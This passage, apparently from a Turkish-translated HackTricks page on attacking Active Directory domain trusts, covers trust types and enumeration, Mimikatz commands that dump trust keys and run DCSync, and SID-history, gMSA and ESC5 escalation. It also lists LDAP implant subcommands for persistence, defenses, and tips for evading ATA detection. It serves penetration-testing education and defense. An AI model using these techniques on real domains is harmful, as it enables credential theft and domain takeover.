- **Çapraz Bağlantı Güven İlişkileri**: "Kısayol güven ilişkileri" olarak da adlandırılan bu ilişkiler, yönlendirme süreçlerini hızlandırmak için alt etki alanları arasında kurulur. Karmaşık ormanlarda kimlik doğrulama yönlendirmeleri genellikle önce orman köküne, ardından hedef etki alanına ulaşır. Çapraz bağlantılar oluşturarak bu yol kısaltılır; bu da özellikle coğrafi olarak dağınık ortamlarda fayda sağlar.
- **Dış Güven İlişkileri**: Bunlar, birbiriyle ilişkili olmayan farklı etki alanları arasında kurulur ve doğaları gereği geçişli değildir. [Microsoft belgelerine](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>) göre, dış güven ilişkileri, orman güven ilişkisiyle bağlı olmayan mevcut ormanın dışındaki bir etki alanındaki kaynaklara erişmek için kullanışlıdır. Dış güven ilişkilerinde SID filtreleme güvenliği artırır.
- **Ağaç Kökü Güven İlişkileri**: Bu güven ilişkileri, orman kök etki alanı ile yeni eklenen bir ağaç kökü arasında otomatik olarak kurulur. Sık karşılaşılmasalar da ağaç kökü güven ilişkileri, ormana yeni etki alanı ağaçları eklemek açısından önemlidir. Bu ilişkiler, ağaçların benzersiz bir etki alanı adını korumasını sağlar ve çift yönlü geçişkenlik sunar. Daha fazla bilgiye [Microsoft'un kılavuzunda](<https://technet.microsoft.com/en-us/library/cc773178(v=ws.10).aspx>) ulaşabilirsiniz.
- **Orman Güven İlişkileri**: Bu güven ilişkisi, iki orman kök etki alanı arasında kurulan çift yönlü, geçişli bir ilişkidir ve güvenliği artırmak için SID filtrelemesini de uygular.
- **MIT Güven İlişkileri**: Bu güven ilişkileri, Windows dışı, [RFC4120 uyumlu](https://tools.ietf.org/html/rfc4120) Kerberos etki alanlarıyla kurulur. MIT güven ilişkileri daha özel niteliktedir ve Windows ekosistemi dışındaki Kerberos tabanlı sistemlerle tümleştirme gerektiren ortamlara yöneliktir.

#### <span class="translation-source-anchor" id="other-differences-in-trusting-relationships"></span>**Güven ilişkilerindeki** diğer farklılıklar

- Bir güven ilişkisi **geçişli** (A, B'ye güvenir; B, C'ye güvenir; öyleyse A, C'ye güvenir) veya **geçişsiz** olabilir.
- Bir güven ilişkisi **çift yönlü güven** (taraflar birbirine güvenir) ya da **tek yönlü güven** (taraflardan yalnızca biri diğerine güvenir) olarak kurulabilir.

### <span class="translation-source-anchor" id="attack-path"></span>Saldırı Yolu

1. Güven ilişkilerini **listeleyin**
2. Herhangi bir **güvenlik sorumlusunun** (kullanıcı/grup/bilgisayar) **diğer etki alanının** kaynaklarına **erişimi** olup olmadığını denetleyin. Bu erişim, ACE girdileri aracılığıyla veya diğer etki alanındaki gruplara üye olmak suretiyle sağlanıyor olabilir. **Etki alanları arasındaki ilişkileri** arayın (güven ilişkisi muhtemelen bu amaçla oluşturulmuştur).
   1. Bu durumda Kerberoasting başka bir seçenek olabilir.
3. Etki alanları arasında **geçiş yapabilen** **hesapları** **ele geçirin** .

Başka bir etki alanındaki kaynaklara erişebilen saldırganlar bunu üç temel mekanizmayla yapabilir:

- **Yerel Grup Üyeliği**: Sorumlular, bir sunucudaki “Yöneticiler” grubu gibi makinelerdeki yerel gruplara eklenerek o makine üzerinde önemli ölçüde denetim elde edebilir.
- **Yabancı Etki Alanı Grubu Üyeliği**: Sorumlular, yabancı etki alanındaki grupların üyeleri de olabilir. Ancak bu yöntemin etkinliği, güven ilişkisinin niteliğine ve grubun kapsamına bağlıdır.
- **Erişim Denetim Listeleri (ACL'ler)**: Sorumlular bir **ACL** içinde, özellikle bir **DACL** içindeki **ACE'lerde** varlıklar olarak belirtilebilir ve böylece belirli kaynaklara erişim elde edebilir. ACL'lerin, DACL'lerin ve ACE'lerin işleyişini daha derinlemesine öğrenmek isteyenler için “[An ACE Up The Sleeve](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)” başlıklı teknik inceleme çok değerli bir kaynaktır.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="find-external-usersgroups-with-permissions"></span>İzinleri olan harici kullanıcıları/grupları bulun

Etki alanındaki yabancı güvenlik sorumlularını bulmak için **`CN=<user_SID>,CN=ForeignSecurityPrincipals,DC=domain,DC=com`** denetleyebilirsiniz. Bunlar **harici bir etki alanından/ormandan** gelen kullanıcı/gruplardır.

Bunu **BloodHound** ile veya PowerView kullanarak denetleyebilirsiniz:

```powershell
# Get users that are i groups outside of the current domain
Get-DomainForeignUser

# Get groups inside a domain with users our
Get-DomainForeignGroupMember
```

### <span class="translation-source-anchor" id="child-to-parent-forest-privilege-escalation"></span>Alt Etki Alanından Üst Etki Alanına Ayrıcalık Yükseltme

```bash
# From PowerView
Get-DomainTrust

SourceName      : sub.domain.local    --> current domain
TargetName      : domain.local        --> foreign domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : WITHIN_FOREST       --> WITHIN_FOREST: Both in the same forest
TrustDirection  : Bidirectional       --> Trust direction (2ways in this case)
WhenCreated     : 2/19/2021 1:28:00 PM
WhenChanged     : 2/19/2021 1:28:00 PM
```

Etki alanı güven ilişkilerini listelemenin diğer yolları:

```bash
# Get DCs
nltest /dsgetdc:<DOMAIN>

# Get all domain trusts
nltest /domain_trusts /all_trusts /v

# Get all trust of a domain
nltest /dclist:sub.domain.local
nltest /server:dc.sub.domain.local /domain_trusts /all_trusts
```

> [!WARNING]
> Biri _Alt --> Üst_ , diğeri ise _Üst_ --> _Alt_ için olmak üzere **2 güven anahtarı** vardır.\
> Geçerli etki alanının kullandığı anahtarı şu komutla alabilirsiniz:
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
> Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\mcorp$"'
> ```

#### <span class="translation-source-anchor" id="sid-history-injection"></span>SID Geçmişi Enjeksiyonu

SID geçmişi enjeksiyonunu kullanarak güven ilişkisini kötüye kullanıp alt/üst etki alanında Kurumsal Yönetici ayrıcalıklarına yükselin:


{{#ref}}
sid-history-injection.md
{{#endref}}

#### <span class="translation-source-anchor" id="exploit-writeable-configuration-nc"></span>Yazılabilir Yapılandırma NC'sini İstismar Etme

Yapılandırma Adlandırma Bağlamının (NC) nasıl istismar edilebileceğini anlamak kritik önem taşır. Yapılandırma NC'si, Active Directory (AD) ortamlarında orman genelindeki yapılandırma verileri için merkezi bir depo görevi görür. Bu veriler, ormandaki her Etki Alanı Denetleyicisine (DC) çoğaltılır; yazılabilir DC'ler, Yapılandırma NC'sinin yazılabilir bir kopyasını tutar. Bundan yararlanmak için **bir DC'de SYSTEM ayrıcalıklarına** sahip olmak gerekir; tercihen bir alt DC'de.

**GPO'yu kök DC sitesine bağlama**

Yapılandırma NC'sinin Sites kapsayıcısı, AD ormanındaki etki alanına katılmış tüm bilgisayarların siteleri hakkındaki bilgileri içerir. Saldırganlar, herhangi bir DC'de SYSTEM ayrıcalıklarıyla çalışarak GPO'ları kök DC sitelerine bağlayabilir. Bu eylem, bu sitelere uygulanan ilkeleri değiştirerek potansiyel olarak kök etki alanını tehlikeye atar.

Derinlemesine bilgi için [SID Filtrelemesini Atlatma](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4) üzerine yapılan araştırmalar incelenebilir.<sup>[[12]](#references)</sup> Bir alt etki alanı DC'sinden site bağlantısı kurmaya yönelik pratik bir iş akışı için [etki alanları arası site GPO'su bağlantısı](acl-persistence-abuse/#cross-domain-site-gpo-linking-from-a-child-dc) konusuna bakın.

**Ormandaki herhangi bir gMSA'yı ele geçirme**

Bir saldırı yöntemi, etki alanındaki ayrıcalıklı gMSA'ları hedef almayı içerir. gMSA parolalarını hesaplamak için gerekli olan KDS Kök anahtarı, Yapılandırma NC'sinde saklanır. Herhangi bir DC'de SYSTEM ayrıcalıklarıyla KDS Kök anahtarına erişmek ve ormandaki herhangi bir gMSA'nın parolalarını hesaplamak mümkündür.

Ayrıntılı analiz ve adım adım yönergeler için şu kaynaklara bakabilirsiniz:


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

Tamamlayıcı devredilmiş MSA saldırısı (BadSuccessor – geçiş özniteliklerinin kötüye kullanılması):


{{#ref}}
badsuccessor-dmsa-migration-abuse.md
{{#endref}}

Ek harici araştırma: [Golden gMSA Trust Attacks](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5).<sup>[[13]](#references)</sup>

**Şema değişikliği saldırısı**

Bu yöntem sabır gerektirir; yeni ayrıcalıklı AD nesnelerinin oluşturulmasını beklemek gerekir. SYSTEM ayrıcalıklarına sahip bir saldırgan, herhangi bir kullanıcıya tüm sınıflar üzerinde tam denetim vermek için AD Şeması'nı değiştirebilir. Bu, yeni oluşturulan AD nesnelerine yetkisiz erişim ve denetim elde edilmesine yol açabilir.

Daha fazla bilgi için [Şema Değişikliği Güven Saldırıları](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6) başlıklı içeriğe bakabilirsiniz.<sup>[[14]](#references)</sup>

**ADCS ESC5 ile DA'dan EA'ya**

ADCS ESC5 güvenlik açığı, ormandaki herhangi bir kullanıcı olarak kimlik doğrulamayı sağlayan bir sertifika şablonu oluşturmak için Açık Anahtar Altyapısı (PKI) nesneleri üzerindeki denetimi hedef alır. PKI nesneleri Yapılandırma NC'sinde bulunduğundan, yazılabilir bir alt DC'nin ele geçirilmesi ESC5 saldırılarının gerçekleştirilmesini sağlar.

Bu konuyla ilgili daha fazla ayrıntıyı [ESC5 ile DA'dan EA'ya](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/) başlıklı içerikte bulabilirsiniz.<sup>[[15]](#references)</sup> ADCS bulunmayan senaryolarda saldırgan, gerekli bileşenleri kurabilir; [Alt Etki Alanı Yöneticilerinden Kurumsal Yöneticilere Yükseltme](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/) başlıklı içerikte ele alındığı üzere.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="external-forest-domain---one-way-inbound-or-bidirectional"></span>Harici Orman Etki Alanı - Tek Yönlü (Gelen) veya Çift Yönlü

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM
```

Bu senaryoda **etki alanınıza harici bir etki alanı tarafından güvenilir** ; bu da o etki alanı üzerinde **belirlenmemiş izinlere** sahip olduğunuz anlamına gelir. **Etki alanınızdaki hangi sorumluların harici etki alanında hangi erişim izinlerine sahip** olduğunu bulmanız ve ardından bunları kötüye kullanmaya çalışmanız gerekir:


{{#ref}}
external-forest-domain-oneway-inbound.md
{{#endref}}

### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Harici Orman Etki Alanı - Tek Yönlü (Giden)

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

Bu senaryoda **etki alanınız** , **farklı etki alanlardaki** sorumlulara bazı **ayrıcalıklar** **güvenir** .

Ancak, **güvenen etki alanı bir etki alanına güvendiğinde** , güvenilen etki alanı **bir kullanıcı oluşturur** ve bu kullanıcının **tahmin edilebilir bir adı** ile **güvenilen etki alanının parolasını parola olarak kullanan** bir hesabı olur. Bu da, güvenen etki alanındaki bir kullanıcıya **erişerek güvenilen etki alanına girmenin** , onu numaralandırmanın ve daha fazla ayrıcalık yükseltmeye çalışmanın mümkün olduğu anlamına gelir:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Güvenilen etki alanını ele geçirmenin bir başka yolu da etki alanı güveninin **ters yönünde** oluşturulmuş bir [**SQL güvenilir bağlantısı**](abusing-ad-mssql.md#mssql-trusted-links) bulmaktır (bu pek yaygın değildir).

Güvenilen etki alanını tehlikeye atmanın bir başka yolu, **güvenilen etki alanındaki bir kullanıcının erişebileceği** bir makinede bekleyip **RDP** üzerinden oturum açmasını sağlamaktır. Ardından saldırgan, RDP oturum sürecine kod enjekte edebilir ve buradan **kurbanın kaynak etki alanına erişebilir** .\
Ayrıca, **kurban sabit diskini bağladıysa**, saldırgan **RDP oturum** sürecinden sabit diskin **başlangıç klasörüne** **arka kapılar** kaydedebilir. Bu tekniğe **RDPInception** denir.


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Etki alanı güven ilişkilerinin kötüye kullanılmasını önleme

### <span class="translation-source-anchor" id="sid-filtering"></span>**SID Filtreleme:**

- Ormanlar arası güven ilişkilerinde SID geçmişi özniteliğinden yararlanan saldırıların riski, tüm ormanlar arası güven ilişkilerinde varsayılan olarak etkin olan SID Filtreleme ile azaltılır. Bu yaklaşım, Microsoft'un tutumuna uygun olarak güvenlik sınırının etki alanı değil orman olduğu kabul edilerek, orman içi güven ilişkilerinin güvenli olduğu varsayımına dayanır.
- Ancak bir sorun var: SID filtreleme uygulamaları ve kullanıcı erişimini aksatabilir; bu nedenle bazen devre dışı bırakılır.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Seçmeli Kimlik Doğrulama:**

- Ormanlar arası güven ilişkilerinde Seçmeli Kimlik Doğrulama kullanılması, iki ormandan gelen kullanıcıların otomatik olarak kimlik doğrulamasından geçmemesini sağlar. Bunun yerine, kullanıcıların güvenilen etki alanı veya ormanı içindeki etki alanlarına ve sunuculara erişmesi için açık izinler gerekir.
- Bu önlemlerin, yazılabilir Yapılandırma Adlandırma Bağlamı'nın (NC) kötüye kullanılmasına veya güven hesabına yönelik saldırılara karşı koruma sağlamadığını belirtmek önemlidir.

[**ired.team'de etki alanı güven ilişkileri hakkında daha fazla bilgi.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>Ana makinedeki implantlardan LDAP tabanlı AD kötüye kullanımı

[LDAP BOF Koleksiyonu](https://github.com/P0142/LDAP-Bof-Collection), bloodyAD tarzı LDAP temel işlemlerini, tamamen ana makinedeki bir implantın (ör. Adaptix C2) içinde çalışan x64 Beacon Object File'ları olarak yeniden uygular. Operatörler paketi `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make` ile derler, `ldap.axs` dosyasını yükler ve ardından beacon'dan `ldap <subcommand>` çağrısını yapar. Tüm trafik, imzalama/mühürleme ile LDAP (389) veya otomatik sertifika güveniyle LDAPS (636) üzerinden mevcut oturum açma güvenlik bağlamını kullanır; dolayısıyla socks proxy'leri ya da disk üzerinde izler gerekmez.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>İmplant tarafında LDAP numaralandırması

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` ve `get-groupmembers`, kısa adları/OU yollarını tam DN'lere çözümler ve ilgili nesneleri döker.
- `get-object`, `get-attribute` ve `get-domaininfo`, rastgele öznitelikleri (güvenlik tanımlayıcıları dâhil) ve `rootDSE` üzerinden orman/etki alanı meta verilerini çeker.
- `get-uac`, `get-spn`, `get-delegation` ve `get-rbcd`, LDAP'tan doğrudan parola kırmaya elverişli adayları, yetki devri ayarlarını ve mevcut [Kaynak Tabanlı Kısıtlı Yetki Devri](resource-based-constrained-delegation.md) tanımlayıcılarını ortaya çıkarır.
- `get-acl` ve `get-writable --detailed`, DACL'yi ayrıştırarak sorumluları, izinleri (GenericAll/WriteDACL/WriteOwner/öznitelik yazma) ve kalıtımı listeler; böylece ACL ayrıcalık yükseltmesi için doğrudan hedefler sunar.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>Ayrıcalık yükseltme ve kalıcılık için LDAP yazma işlemleri

- Nesne oluşturma BOF'ları (`add-user`, `add-computer`, `add-group`, `add-ou`), OU izinlerinin bulunduğu her yerde operatörün yeni sorumlular veya makine hesapları hazırlamasını sağlar. `add-groupmember`, `set-password`, `add-attribute` ve `set-attribute`, yazma özelliği izinleri bulunduktan sonra hedefleri doğrudan ele geçirir.
- `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` ve `add-dcsync` gibi ACL odaklı komutlar, herhangi bir AD nesnesi üzerindeki WriteDACL/WriteOwner izinlerini, parola sıfırlamaya, grup üyeliğini denetlemeye, veya PowerShell/ADSI izleri bırakmadan DCSync çoğaltma ayrıcalıklarına dönüştürür. `remove-*` karşılıkları enjekte edilen ACE'leri temizler.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Yetki devri, Kerberoasting ve Kerberos kötüye kullanımı

- `add-spn`/`set-spn`, ele geçirilmiş bir kullanıcıyı anında Kerberoasting'e açık hâle getirir; `add-asreproastable` (UAC geçişi), parolaya dokunmadan kullanıcıyı AS-REP Roasting için işaretler.
- Yetki devri makroları (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`), işaretçi üzerinden `msDS-AllowedToDelegateTo` özniteliğini, UAC bayraklarını veya `msDS-AllowedToActOnBehalfOfOtherIdentity` özniteliğini yeniden yazar; kısıtlı/kısıtsız/RBCD saldırı yollarını etkinleştirir ve uzaktan PowerShell ya da RSAT ihtiyacını ortadan kaldırır.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>sidHistory enjeksiyonu, OU taşıma ve saldırı yüzeyini şekillendirme

- `add-sidhistory`, denetlenen bir asılın SID geçmişine ayrıcalıklı SID'ler enjekte eder ([SID-Geçmişi Enjeksiyonu](sid-history-injection.md) bölümüne bakın) ve tamamen LDAP/LDAPS üzerinden gizli erişim devralma olanağı sağlar.
- `move-object`, bilgisayarların veya kullanıcıların DN/OU konumunu değiştirerek saldırganın `set-password`, `add-groupmember` veya `add-spn` komutlarını kullanmadan önce varlıkları devredilmiş hakların kapsamına almasını sağlar. Taşıma izinleri ve devralma denetimleri için [OU taşıma ve devralınan haklar](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions) bölümüne bakın.
- Kapsamı titizlikle belirlenmiş kaldırma komutları (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember` vb.), operatör kimlik bilgilerini veya kalıcılık mekanizmasını elde ettikten sonra hızlı geri alma olanağı sunarak telemetriyi en aza indirir.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure ve Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Bazı Genel Savunmalar

[**Kimlik bilgilerini nasıl koruyacağınız hakkında daha fazla bilgi edinin.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Kimlik Bilgilerini Korumaya Yönelik Savunma Önlemleri**

- **Etki Alanı Yöneticilerine Getirilen Kısıtlamalar**: Etki Alanı Yöneticilerinin yalnızca Etki Alanı Denetleyicilerinde oturum açmasına izin verilmesi, başka ana bilgisayarlarda kullanılmamaları önerilir.
- **Hizmet Hesabı Ayrıcalıkları**: Güvenliği korumak için hizmetler Etki Alanı Yöneticisi (DA) ayrıcalıklarıyla çalıştırılmamalıdır.
- **Ayrıcalıkların Süreyle Sınırlandırılması**: DA ayrıcalıkları gerektiren görevlerde bu ayrıcalıkların kullanım süresi sınırlandırılmalıdır. Bu şu şekilde yapılabilir: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **LDAP aktarma saldırılarını azaltma**: 2889/3074/3075 Olay Kimliklerini denetleyin, ardından LDAP ortadaki adam/aktarma girişimlerini engellemek için DC'lerde ve istemcilerde LDAP imzalamayı ve LDAPS kanal bağlamayı zorunlu kılın.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Impacket etkinliğinin protokol düzeyinde parmak izi

Yaygın AD saldırı tekniklerini tespit etmek istiyorsanız, yeniden adlandırılmış ikili dosyalar, hizmet adları, geçici toplu iş dosyaları veya çıktı yolları gibi **operatörün denetimindeki yapıtları tek başına temel almayın** . Yasal Windows istemcilerinin [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC ve WMI trafiğini nasıl oluşturduğuna ilişkin bir temel oluşturun; ardından operatör `psexec.py` dosyasını düzenledikten sonra bile kalan **uygulama farklılıklarını** arayın, `wmiexec.py`, `dcomexec.py`, `atexec.py` veya `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Tek başına yüksek güvenle kullanılabilecek göstergeler** (kendi temel ölçümünüzle doğruladıktan sonra):
  - `auth_context_id = 79231 + ctx_id` kullanan kimliği doğrulanmış DCE/RPC
  - `0xff` ile doldurulmuş DCE/RPC kimlik doğrulama dolgusu
  - Ham Kerberos `AP-REQ`'yi doğrudan SPNEGO `mechToken` içine yerleştiren LDAP Kerberos bağlamaları
  - ASCII'ye benzer `ClientGuid` değerleri içeren SMB2/3 negotiate istekleri
  - Standart dışı `//./root/cimv2` ad alanını kullanan WMI `IWbemLevel1Login::NTLMLogin`
  - Sabit kodlanmış Kerberos nonce değerleri
- **Korelasyon/puanlama özellikleri olarak kullanılması daha uygun olanlar**:
  - Seyrek veya yinelenen Kerberos etype listeleri, alışılmadık/eksik `PA-DATA` ya da yerel Windows'tan farklı etype sıralaması içeren TGS-REQ'ler
  - Sürüm bilgisi eksik NTLM Type 1 mesajları veya ana bilgisayar adı boş olan Type 3 mesajları
  - SPNEGO yerine DCE/RPC üzerinden taşınan ham NTLMSSP, eksik DCE/RPC doğrulama son ekleri veya SPNEGO/Kerberos OID uyuşmazlıkları
  - Aynı ana bilgisayar/kullanıcı/oturum/zaman aralığındaki bu özelliklerden birkaçının birlikte görülmesi, tek bir zayıf alandan çok daha güçlü bir göstergedir
- **Bağımsız uyarılar olarak değil, zenginleştirme amacıyla kullanın**:
  - Varsayılan dosya adları, çıktı yolları, rastgele hizmet adları, geçici toplu iş dosyası adları, varsayılan bilgisayar hesabı adları ve araçlara özgü HTTP/WebDAV/RDP/MSSQL dizeleri
  - Operatörlerin bunları değiştirmesi kolaydır; en iyi kullanım alanları, protokoller arası bir kümenin neden şüpheli olduğunu açıklamaktır
- **Operasyonel notlar**:
  - Bu sinyallerden bazıları, şifresi çözülmüş trafik, [PCAP/Zeek ayrıştırması](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW veya hizmet tarafı görünürlüğü gerektirir
  - Uyarılara dönüştürmeden önce Samba/Linux istemcileri, cihazlar ve eski yazılımlarla doğrulayın
  - Temel davranış hakkında güveniniz arttıkça tespitleri zenginleştirmeden avcılığa, ardından uyarılara taşıyın

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Aldatma Tekniklerini Uygulama**

- Aldatma uygulaması, parola süresi dolmayacak şekilde ayarlanmış veya Yetki Devri için Güvenilir olarak işaretlenmiş sahte kullanıcılar ya da bilgisayarlar gibi tuzaklar kurmayı içerir. Ayrıntılı bir yaklaşım, belirli haklara sahip kullanıcılar oluşturmayı veya onları yüksek ayrıcalıklı gruplara eklemeyi kapsar.<sup>[[2]](#references)</sup>
- Pratik bir örnek, şu araçların kullanılmasını içerir: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Aldatma tekniklerinin uygulanması hakkında daha fazla bilgiye [GitHub'daki Deploy-Deception](https://github.com/samratashok/Deploy-Deception) sayfasından ulaşabilirsiniz.

### <span class="translation-source-anchor" id="identifying-deception"></span>**Aldatmayı Tespit Etme**

- **Kullanıcı Nesneleri İçin**: Şüpheli göstergeler arasında alışılmadık ObjectSID, seyrek oturum açma, oluşturulma tarihleri ve düşük sayıda hatalı parola denemesi bulunur.
- **Genel Göstergeler**: Olası tuzak nesnelerin özniteliklerini gerçek nesnelerinkiyle karşılaştırmak tutarsızlıkları ortaya çıkarabilir. [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster) gibi araçlar bu tür aldatmacaları tespit etmeye yardımcı olabilir.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Tespit Sistemlerini Atlatma**

- **Microsoft ATA Tespitinden Kaçınma**:
  - **Kullanıcı Numaralandırması**: ATA tespitini önlemek için Etki Alanı Denetleyicilerinde oturum numaralandırmasından kaçının.
  - **Bilet Taklidi**: Bilet oluşturmak için **aes** anahtarlarını kullanmak, NTLM'ye düşürme yapmayarak tespitten kaçınmaya yardımcı olur.
  - **DCSync Saldırıları**: ATA tespitinden kaçınmak için Etki Alanı Denetleyicisi olmayan bir bilgisayardan yürütme önerilir; doğrudan bir Etki Alanı Denetleyicisinden yürütme uyarıları tetikler.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Etki Alanı Güven İlişkilerine Saldırı Rehberi](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Active Directory'de Aldatma İçin Güven İlişkileri Oluşturma](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [Etki Alanı Yöneticisinden Kurumsal Yöneticiye](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [LDAP BOF Koleksiyonu – Active Directory İstismarı İçin Bellek İçi LDAP Araç Seti](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! NTLM Hash'lerini Kelime Listesi Olarak Silahlandırma](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [Barbhack 2025 CTF (NetExec AD Lab) – Korsanlar](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – Impacket'ı İnceleme](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: Netlogon aracılığıyla Active Directory Hesaplarını Ele Geçirme](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - CVE-2020-1472 ile ilişkili Netlogon güvenli kanal bağlantılarındaki değişiklikleri yönetme](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Unutulmuş Null Session ve MS-RPC arayüzlerine bir yolculuk](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [Etki alanları arasında güvenlik sınırı olarak SID filtresi mi? (4. Bölüm) - SID filtrelemesini atlatma araştırması](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [Etki alanları arasında güvenlik sınırı olarak SID filtresi mi? (5. Bölüm) - Golden GMSA güven ilişkisi saldırısı - alt etki alanından üst etki alanına](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [Etki alanları arasında güvenlik sınırı olarak SID filtresi mi? (6. Bölüm) - Şema değişikliği güven ilişkisi saldırısı - alt etki alanından üst etki alanına](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [ESC5 ile DA'dan EA'ya](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [AD CS'yi kötüye kullanarak alt etki alanı yöneticilerinden kurumsal yöneticilere 5 dakikada yükselme: devam yazısı](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [Gizli Bir ACE: Active Directory DACL Arka Kapılarını Tasarlama](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [NetExec pre2k modülü kaynak kodu](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Microsoft ADSchema - msDS-GroupMSAMembership özniteliği](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf - HTB Pirate](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
